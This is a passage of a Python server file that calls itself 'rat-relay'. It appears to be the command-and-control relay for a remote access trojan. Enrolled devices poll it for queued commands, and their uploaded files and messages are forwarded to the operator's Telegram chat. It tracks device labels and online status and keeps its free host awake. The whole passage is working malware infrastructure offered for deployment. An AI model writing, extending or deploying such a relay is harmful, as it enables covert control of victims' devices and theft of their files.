        as_photo = bool(want_photo and len(data) <= 10 * 1024 * 1024 and mime.startswith("image/"))
        dev = get_device(session["kid"])
        with STATE.lock:
            info = STATE.keys.get(session["kid"])
            if isinstance(info, dict) and not dev.label:
                dev.label = str(info.get("label", ""))
        prefix = f"[{dev.label}] " if dev.label else ""
        caption = (fields.get("caption") or "").strip()
        caption = (prefix + caption) if caption else prefix.strip()
        result = tg_send_file(owner, filename, mime, data, caption, as_photo)
        if not result.get("ok"):
            self.send_envelope_error(502, "TELEGRAM_ERROR", str(result.get("description", "telegram error"))[:300])
            return
        refresh_session(token, session)
        self.send_envelope_ok({"delivered": True, "bytes": len(data), "filename": filename}, "File delivered.")

    def handle_client_poll(self):
        token = token_from_request(self.headers)
        parsed_query = urllib.parse.parse_qs(urllib.parse.urlsplit(self.path).query, keep_blank_values=True)
        if not token:
            token = (parsed_query.get("sessionToken") or parsed_query.get("token") or [""])[0].strip()
        session = lookup_session(token)
        if not session:
            self.send_envelope_error(401, "SESSION_EXPIRED", "session missing, expired, or revoked; activate license again")
            return
        try:
            offset = int((parsed_query.get("offset") or ["0"])[0])
        except ValueError:
            offset = 0
        try:
            timeout = float((parsed_query.get("timeout") or ["25"])[0])
        except ValueError:
            timeout = 25.0
        timeout = max(0.0, min(MAX_POLL_TIMEOUT, timeout))
        dev = get_device(session["kid"])
        messages = wait_commands(dev, offset, timeout)
        with dev.cond:
            dev.last_seen = time.time()
        refresh_session(token, session)
        self.send_envelope_ok({
            "updates": [{"update_id": uid, "text": text} for uid, text in messages],
        }, "OK")

    def authenticate(self):
        parsed = urllib.parse.urlsplit(self.path)
        query = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
        key = self.headers.get("X-Rat-Key") or (query.get("key", [""])[0])
        verified = verify_key(key)
        if not verified:
            self.send_json(401, {"ok": False, "error_code": 401, "description": "invalid or revoked license key"})
            return None
        kid, canonical = verified
        label = self.headers.get("X-Rat-Label", "")
        device = self.headers.get("X-Rat-Device", "")
        label = urllib.parse.unquote(label).strip()[:48]
        device = urllib.parse.unquote(device).strip()[:48]
        if not label:
            with STATE.lock:
                info = STATE.keys.get(kid)
                if info:
                    label = info.get("label", "")
        dev = touch_device(kid, canonical, label, device)
        return kid, canonical, dev, query

    def do_GET(self):
        try:
            self.route_get()
        except (BrokenPipeError, ConnectionResetError):
            pass
        except Exception as error:
            print(f"[http] GET {self.path} failed: {error}")
            try:
                self.send_json(500, {"ok": False, "error_code": 500, "description": "internal error"})
            except Exception:
                pass

    def route_get(self):
        parsed = urllib.parse.urlsplit(self.path)
        path = parsed.path.rstrip("/") or "/"
        if path == "/":
            with STATE.lock:
                owner_bound = STATE.owner_chat_id is not None
                key_count = len(STATE.keys)
                admin_count = len(STATE.admins)
            devices = [get_device(kid) for kid in known_kids()]
            self.send_json(200, {
                "ok": True,
                "service": "rat-relay",
                "app": APP_NAME,
                "application_id": APP_ID,
                "owner_bound": owner_bound,
                "keys": key_count,
                "admins": admin_count,
                "uptime_seconds": int(time.time() - STARTED_AT),
                "devices": [{
                    "id": dev.kid,
                    "label": dev.label,
                    "online": bool(dev.last_seen and time.time() - dev.last_seen < ONLINE_WINDOW_SECONDS),
                } for dev in devices],
            })
            return
        if path == "/healthz":
            self.send_json(200, {"ok": True})
            return
        if path == "/api/poll":
            auth = self.authenticate()
            if not auth:
                return
            kid, canonical, dev, query = auth
            try:
                offset = int(query.get("offset", ["0"])[0])
            except ValueError:
                offset = 0
            try:
                timeout = float(query.get("timeout", ["25"])[0])
            except ValueError:
                timeout = 25.0
            timeout = max(0.0, min(MAX_POLL_TIMEOUT, timeout))
            messages = wait_commands(dev, offset, timeout)
            with dev.cond:
                dev.last_seen = time.time()
            if messages:
                payload = [{
                    "update_id": uid,
                    "message": {
                        "message_id": uid,
                        "chat": {"id": 1, "type": "private"},
                        "text": text,
                    },
                } for uid, text in messages]
                self.send_json(200, {"ok": True, "result": payload})
            else:
                self.send_json(200, {"ok": True, "result": []})
            return
        if path == "/api/v1/client/poll":
            self.handle_client_poll()
            return
        self.send_json(404, {"ok": False, "error_code": 404, "description": "not found"})

    def do_POST(self):
        try:
            self.route_post()
        except (BrokenPipeError, ConnectionResetError):
            pass
        except Exception as error:
            print(f"[http] POST {self.path} failed: {error}")
            try:
                self.send_json(500, {"ok": False, "error_code": 500, "description": "internal error"})
            except Exception:
                pass

    def route_post(self):
        parsed = urllib.parse.urlsplit(self.path)
        path = parsed.path.rstrip("/") or "/"
        if path == "/api/v1/client/init":
            self.handle_client_init()
            return
        if path == "/api/v1/client/license/activate":
            self.handle_client_activate()
            return
        if path == "/api/v1/client/session/check":
            self.handle_client_session_check()
            return
        if path in ("/api/v1/client/data", "/api/v1/client/send"):
            self.handle_client_data()
            return
        if path == "/api/v1/client/file":
            self.handle_client_file()
            return
        if path == "/api/v1/client/poll":
            self.handle_client_poll()
            return
        if path == "/api/sendMessage":
            auth = self.authenticate()
            if not auth:
                return
            kid, canonical, dev, query = auth
            body = self.read_body(MAX_JSON_BODY)
            if body is None:
                self.send_json(413, {"ok": False, "error_code": 413, "description": "body too large"})
                return
            text = ""
            content_type = (self.headers.get("Content-Type") or "").lower()
            if "application/json" in content_type:
                try:
                    payload = json.loads(body.decode("utf-8"))
                    if isinstance(payload, dict):
                        text = str(payload.get("text", ""))
                except (ValueError, UnicodeDecodeError):
                    text = ""
            else:
                form = urllib.parse.parse_qs(body.decode("utf-8", "replace"), keep_blank_values=True)
                text = form.get("text", [""])[0]
            if not text:
                self.send_json(400, {"ok": False, "error_code": 400, "description": "text is required"})
                return
            owner = key_owner_chat(kid)
            if owner is None:
                self.send_json(503, {"ok": False, "error_code": 503, "description": "owner chat not bound; send /start to the bot"})
                return
            prefix = f"[{dev.label}] " if dev.label else ""
            result = tg_send_message(owner, prefix + text)
            if not result.get("ok"):
                self.send_json(502, {"ok": False, "error_code": 502, "description": result.get("description", "telegram error")})
                return
            self.send_json(200, {"ok": True})
            return

        if path == "/api/sendFile":
            auth = self.authenticate()
            if not auth:
                return
            kid, canonical, dev, query = auth
            body = self.read_body(MAX_UPLOAD + 1_000_000)
            if body is None:
                self.send_json(413, {"ok": False, "error_code": 413, "description": "upload exceeds limit"})
                return
            fields, files = parse_multipart(self.headers.get("Content-Type", ""), body)
            if fields is None or not files:
                self.send_json(400, {"ok": False, "error_code": 400, "description": "multipart file is required"})
                return
            file_part = files[0]
            data = file_part["data"]
            if not data:
                self.send_json(400, {"ok": False, "error_code": 400, "description": "file is empty"})
                return
            owner = key_owner_chat(kid)
            if owner is None:
                self.send_json(503, {"ok": False, "error_code": 503, "description": "owner chat not bound; send /start to the bot"})
                return
            filename = file_part["filename"] or "file.bin"
            mime = file_part["mime"] or mimetypes.guess_type(filename)[0] or "application/octet-stream"
            want_photo = str(fields.get("photo", "0")).lower() in ("1", "true", "yes")
            as_photo = bool(want_photo and len(data) <= 10 * 1024 * 1024 and mime.startswith("image/"))
            caption = (fields.get("caption") or "").strip()
            prefix = f"[{dev.label}] " if dev.label else ""
            if caption:
                caption = prefix + caption
            elif prefix:
                caption = prefix.strip()
            result = tg_send_file(owner, filename, mime, data, caption, as_photo)
            if not result.get("ok"):
                self.send_json(502, {"ok": False, "error_code": 502, "description": result.get("description", "telegram error")})
                return
            self.send_json(200, {"ok": True})
            return

        self.send_json(404, {"ok": False, "error_code": 404, "description": "not found"})


# --------------------------------------------------------------------------
# Entry point
# --------------------------------------------------------------------------

def init() -> None:
    global BOT_TOKEN, OWNER_CHAT_ID, BIND_CODE, KEY_SECRET, PUBLIC_URL, STATE
    global APP_NAME, APP_OWNER_ID, APP_SECRET, APP_VERSION, APP_ID, SESSION_TTL_SECONDS
    BOT_TOKEN = os.environ.get("BOT_TOKEN", "").strip()
    BIND_CODE = os.environ.get("BIND_CODE", "").strip()
    PUBLIC_URL = (os.environ.get("PUBLIC_URL") or os.environ.get("RENDER_EXTERNAL_URL") or "").strip().rstrip("/")
    KEY_SECRET = os.environ.get("KEY_SECRET", "").strip()
    APP_NAME = os.environ.get("APP_NAME", APP_NAME).strip() or APP_NAME
    # Brand locked to Mark (multi-app generic relay).
    APP_NAME = "Mark"
    APP_OWNER_ID = os.environ.get("APP_OWNER_ID", APP_OWNER_ID).strip() or APP_OWNER_ID
    APP_SECRET = os.environ.get("APP_SECRET", APP_SECRET).strip() or APP_SECRET
    APP_VERSION = os.environ.get("APP_VERSION", APP_VERSION).strip() or APP_VERSION
    try:
        SESSION_TTL_SECONDS = max(60, int(os.environ.get("SESSION_TTL_SECONDS", str(SESSION_TTL_SECONDS))))
    except ValueError:
        SESSION_TTL_SECONDS = 3600
    APP_ID = "app_" + hashlib.sha256((APP_OWNER_ID + ":" + APP_NAME).encode("utf-8")).hexdigest()[:20]
    data_dir = os.environ.get("DATA_DIR", "").strip() or os.path.join(os.path.dirname(os.path.abspath(__file__)), "data")
    os.makedirs(data_dir, exist_ok=True)

    if not KEY_SECRET:
        secret_path = os.path.join(data_dir, "key_secret.txt")
        try:
            with open(secret_path, "r", encoding="utf-8") as handle:
                KEY_SECRET = handle.read().strip()
        except OSError:
            KEY_SECRET = ""
        if not KEY_SECRET:
            KEY_SECRET = secrets.token_hex(32)
            try:
                with open(secret_path, "w", encoding="utf-8") as handle:
                    handle.write(KEY_SECRET + "\n")
            except OSError:
                pass
            print(f"[init] generated KEY_SECRET={KEY_SECRET}")

    env_owner = os.environ.get("OWNER_CHAT_ID", "").strip()
    remote_chat = None
    if env_owner:
        try:
            remote_chat = int(env_owner)
        except ValueError:
            print("[init] OWNER_CHAT_ID is not numeric; ignoring")
    STATE = State(data_dir, remote_chat_id=remote_chat)
    if remote_chat is not None:
        STATE.owner_chat_id = remote_chat
    with STATE.lock:
        if STATE.owner_chat_id is not None:
            for info in STATE.keys.values():
                if isinstance(info, dict) and info.get("owner") is None:
                    info["owner"] = STATE.owner_chat_id
            STATE.save()
    print(f"[init] owner_bound={STATE.owner_chat_id is not None} admins={len(STATE.admins)} keys={len(STATE.keys)} app={APP_NAME}/{APP_ID} session_ttl={SESSION_TTL_SECONDS}s public_url={PUBLIC_URL or '-'}")


def keepalive_loop() -> None:
    """Ping our own public URL every 5 minutes so Render's free tier stays awake."""
    base = (os.environ.get("RENDER_EXTERNAL_URL") or PUBLIC_URL or "").strip().rstrip("/")
    if not base:
        return
    target = base + "/healthz"
    while True:
        time.sleep(300)
        try:
            with urllib.request.urlopen(target, timeout=20) as resp:
                resp.read(64)
        except Exception as exc:
            print(f"[keepalive] ping failed: {exc}", flush=True)


def main() -> int:
    if not os.environ.get("BOT_TOKEN", "").strip():
        print("BOT_TOKEN env is required", file=sys.stderr)
        return 1
    init()
    port = int(os.environ.get("PORT", "8080"))
    threading.Thread(target=telegram_loop, name="telegram-poll", daemon=True).start()
    if os.environ.get("RENDER") or os.environ.get("RENDER_EXTERNAL_URL"):
        threading.Thread(target=keepalive_loop, name="keepalive", daemon=True).start()
    server = ThreadingHTTPServer(("0.0.0.0", port), Handler)
    server.daemon_threads = True
    print(f"[init] listening on 0.0.0.0:{port}", flush=True)
    try:
        server.serve_forever(poll_interval=0.5)
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
